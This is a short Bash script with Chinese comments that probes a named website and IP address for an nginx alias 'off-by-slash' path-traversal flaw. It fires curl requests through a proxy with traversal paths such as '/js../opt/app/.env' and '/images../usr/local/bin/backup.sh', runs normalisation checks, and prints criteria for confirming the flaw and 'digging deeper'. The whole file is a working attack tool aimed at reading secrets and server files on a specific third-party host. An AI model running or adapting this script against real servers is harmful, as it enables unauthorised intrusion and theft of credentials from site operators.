#!/usr/bin/env bash
# nginx 静态段「无点段」off-by-slash 判定器
# 用法: T_HOST=bitiantian.xyz T_IP=47.85.10.247 REAL=/js/btt-cms.js bash 本脚本
set -u
PROXY="${PROXY:-http://127.0.0.1:17890}"
HOST="${T_HOST:?}"; IP="${T_IP:?}"; UA="${ARTEX_UA:-Mozilla/5.0}"
REAL="${REAL:-/js/btt-cms.js}"

g() { # $1=path $2=tag
  curl -sS -m 25 --path-as-is -x "$PROXY" --connect-to "$HOST:443:$IP:443" \
    -H "User-Agent: $UA" -H "Accept: */*" -D "h_$2.txt" -o "b_$2.bin" \
    -w "$2 code=%{http_code} size=%{size_download}\n" "https://$HOST$1" 2>"e_$2.txt" \
  || echo "$2 LEDGE_FAIL rc=$? (链路失败，作废不计阴性)"
}

# 1 基线 + 2 阳性对照
g "/README.md" base_doc
g "/zz-nx-$RANDOM" base_404
g "$REAL" ctl
sleep 2.5
# 2 无点段越界变体
for p in "/js../opt/app/.env" "/js..%2fopt%2fapp%2f.env" "/css..%2fopt%2fapp%2f.env" \
         "/images../usr/local/bin/backup.sh" "/partials../topbar.html" "/partials/..%2ftopbar.html"; do
  g "$p" "v_$(echo "$p" | md5sum | cut -c1-6)"; sleep 2.5
done
# 3 归一化判据组（决定 off-by-slash 是否成立）
base="${REAL#*/js/}"
for p in "/jsfoo/$base" "/js./$base" "/js/./$base" "/js//$base" "//js/$base" "/js%2f$base"; do
  g "$p" "n_$(echo "$p" | md5sum | cut -c1-6)"; sleep 2.5
done
echo "--- 判据 ---"
echo "1) /js./real 若 200 且 etag 与 /js/real 一致 => alias 无尾斜杠 off-by-slash 成立，继续深挖"
echo "2) /js./real 404 而 /js/./real 200 同 etag => 归一化正常 + location 非无尾斜杠 alias => 该形态封盘"
echo "3) 404 且 body md5 与 base_404 一致 => 统一 404 阴性；400/150B => 前置归一化拒绝"